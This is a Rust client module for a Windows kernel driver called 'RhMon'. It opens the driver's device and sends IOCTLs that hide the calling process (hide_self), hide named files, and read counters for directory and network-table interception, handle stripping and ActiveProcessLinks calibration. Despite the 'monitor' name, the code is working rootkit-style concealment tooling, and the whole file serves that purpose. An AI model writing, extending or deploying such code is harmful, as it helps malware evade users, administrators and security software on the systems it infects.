//! Optional driver client.  Opens `\\.\RhMon` and drives the rhmon filter driver.
//!
//! IOCTLs MUST match `driver/rhmon/RhMon.h`:
//! `CTL_CODE(FILE_DEVICE_UNKNOWN, 0x801..0x806, METHOD_BUFFERED, FILE_ANY_ACCESS)`
//! = `0x00222004 / 0x00222008 / 0x0022200C / 0x00222010 / 0x00222014 / 0x00222018`.
//! (The pre-redesign driver used 0x800-based codes; those no longer exist.)

use windows::Win32::Foundation::{CloseHandle, HANDLE};
use windows::Win32::Storage::FileSystem::{
    CreateFileW, FILE_ATTRIBUTE_NORMAL, FILE_GENERIC_READ, FILE_GENERIC_WRITE, FILE_SHARE_READ, FILE_SHARE_WRITE, OPEN_EXISTING,
};
use windows::Win32::System::IO::DeviceIoControl;
use windows::core::HSTRING;

const ENABLE: u32 = 0x0022_2004;
const ADD_PID: u32 = 0x0022_2008;
const DEL_PID: u32 = 0x0022_200C;
const ADD_FILE: u32 = 0x0022_2010;
const DEL_FILE: u32 = 0x0022_2014;
const STATE_CODE: u32 = 0x0022_2018;

/// Wire mirror of `RHMON_STATE` in RhMon.h (8 ULONGs).
#[repr(C)]
#[derive(Debug, Clone, Copy, Default, PartialEq, Eq)]
pub struct RhmonState {
    pub enabled: u32,
    pub pids: u32,
    pub files: u32,
    pub dir_hits: u32,
    pub nsi_hits: u32,
    pub ob_strips: u32,
    pub links_offset: u32,
    pub calibrated: u32,
}

/// Wire mirror of `RHMON_NAME` in RhMon.h.
#[repr(C)]
struct RhmonName {
    len: u16,
    buf: [u16; 260],
}

fn open() -> Option<HANDLE> {
    unsafe {
        CreateFileW(&HSTRING::from("\\\\.\\RhMon"), FILE_GENERIC_READ.0 | FILE_GENERIC_WRITE.0,
            FILE_SHARE_READ | FILE_SHARE_WRITE, None, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, None).ok()
    }
}

fn ioctl(code: u32, inp: Option<*const u8>, in_len: u32, out: Option<*mut u8>, out_len: u32) -> bool {
    let Some(h) = open() else { return false };
    let mut done = 0u32;
    // SAFETY: buffers/lengths are caller-provided and match the IOCTL contract;
    // the handle is closed on every path.
    let ok = unsafe {
        DeviceIoControl(h, code, inp.map(|p| p as *const _), in_len,
            out.map(|p| p as *mut _), out_len, Some(&mut done), None).is_ok()
    };
    unsafe { let _ = CloseHandle(h); }
    ok
}

pub fn available() -> bool {
    match open() {
        Some(h) => { unsafe { let _ = CloseHandle(h); } true }
        None => false,
    }
}

pub fn enable() -> bool {
    ioctl(ENABLE, None, 0, None, 0)
}

pub fn hide_self() -> bool {
    let pid = std::process::id();
    ioctl(ADD_PID, Some(&pid as *const u32 as *const u8), 4, None, 0)
}

pub fn unhide_self() -> bool {
    let pid = std::process::id();
    ioctl(DEL_PID, Some(&pid as *const u32 as *const u8), 4, None, 0)
}

pub fn clear() {
    let _ = unhide_self();
}

pub fn add_file(name: &str) -> bool {
    let mut n = RhmonName { len: 0, buf: [0; 260] };
    let units: Vec<u16> = name.encode_utf16().take(260).collect();
    n.len = (units.len() * 2) as u16;
    n.buf[..units.len()].copy_from_slice(&units);
    ioctl(ADD_FILE, Some(&n as *const RhmonName as *const u8),
        std::mem::size_of::<RhmonName>() as u32, None, 0)
}

pub fn remove_file(name: &str) -> bool {
    let mut n = RhmonName { len: 0, buf: [0; 260] };
    let units: Vec<u16> = name.encode_utf16().take(260).collect();
    n.len = (units.len() * 2) as u16;
    n.buf[..units.len()].copy_from_slice(&units);
    ioctl(DEL_FILE, Some(&n as *const RhmonName as *const u8),
        std::mem::size_of::<RhmonName>() as u32, None, 0)
}

pub fn state() -> Option<RhmonState> {
    let mut st = RhmonState::default();
    let ok = ioctl(STATE_CODE, None, 0, Some(&mut st as *mut RhmonState as *mut u8),
        std::mem::size_of::<RhmonState>() as u32);
    ok.then_some(st)
}

/// True when the driver loaded and calibrated its ActiveProcessLinks offset
/// (the old `hooks_installed` gate; the redesign installs no inline hooks).
pub fn hooks_installed() -> bool {
    state().map(|s| s.calibrated == 1).unwrap_or(false)
}

pub fn calibrated() -> bool {
    hooks_installed()
}
